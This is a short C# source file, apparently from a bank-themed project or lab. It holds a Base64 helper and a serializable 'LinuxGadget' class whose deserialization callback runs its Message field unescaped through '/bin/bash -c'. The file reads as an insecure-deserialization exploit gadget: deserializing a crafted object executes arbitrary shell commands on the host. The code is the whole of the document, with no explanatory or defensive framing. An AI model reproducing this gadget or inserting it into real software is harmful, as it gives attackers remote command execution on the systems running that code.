using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.Runtime.Serialization;
using System.Diagnostics;

namespace NagarikBank.Helpers
{
    public static class EncoderUtils
    {
        public static string Base64Encode(string plainText)
        {
            var plainTextBytes = Encoding.UTF8.GetBytes(plainText);
            return Convert.ToBase64String(plainTextBytes);
        }
        public static string Base64Decode(string base64EncodedData)
        {
            var base64EncodedBytes = Convert.FromBase64String(base64EncodedData);
            return Encoding.UTF8.GetString(base64EncodedBytes);
        }
    }

    [Serializable]
    public class LinuxGadget
    {
        public string Message { get; set; }

        [OnDeserialized]
        internal void OnDeserializedMethod(StreamingContext context)
        {
            var psi = new ProcessStartInfo
            {
                FileName = "/bin/bash",
                Arguments = $"-c \"{Message}\"",
                RedirectStandardOutput = false,
                UseShellExecute = false,
                CreateNoWindow = true
            };
            Process.Start(psi);
        }
    }    
}
